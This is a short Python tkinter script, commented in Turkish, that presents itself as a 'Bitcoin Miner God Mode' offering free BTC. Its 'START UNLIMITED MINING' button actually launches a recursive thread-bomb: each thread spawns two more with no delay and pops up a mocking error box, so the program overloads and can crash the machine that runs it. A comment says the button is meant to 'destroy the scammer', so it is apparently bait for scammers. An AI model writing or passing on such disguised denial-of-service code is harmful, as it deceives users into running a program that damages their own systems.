import tkinter as tk
from tkinter import messagebox
import threading

def instant_chaos():
    # Görünmez ana kontrol birimi
    root = tk.Tk()
    root.withdraw()
    
    # Gecikme YOK! Direkt olarak yeni kopyaları tetikle.
    # Bu döngü işlemcinin limitlerini zorlar.
    for _ in range(2):
        threading.Thread(target=instant_chaos, daemon=True).start()
    
    # Mesaj kutusu - Bu kutu ekranda belirdiği an arkada yüzlercesi daha açılmış olacak
    messagebox.showerror("CRITICAL_SYSTEM_FAILURE", 
        "IDOT DETECTED!\n"
        "NO PAUSE. NO MERCY.\n"
        "TROLLING SPEED: MAXIMUM!")
    
    root.destroy()

def start_destruction():
    label.config(text="STATUS: TOTAL OVERLOAD", fg="red")
    # İlk büyük patlamayı 10 koldan başlatıyoruz
    for _ in range(10):
        threading.Thread(target=instant_chaos, daemon=True).start()

# --- Ana Arayüz ---
window = tk.Tk()
window.title("Bitcoin Miner God Mode V.100")
window.geometry("400x200")
window.configure(bg='darkred')

label = tk.Label(window, text="GENERATE 5.0 BTC - NO LIMITS", fg="white", bg="darkred", font=("Arial", 12, "bold"))
label.pack(pady=20)

# Dolandırıcıyı yok edecek buton
start_button = tk.Button(window, text="START UNLIMITED MINING", command=start_destruction, 
                         bg="black", fg="white", font=("Arial", 12, "bold"), height=2)
start_button.pack(pady=10)

window.mainloop()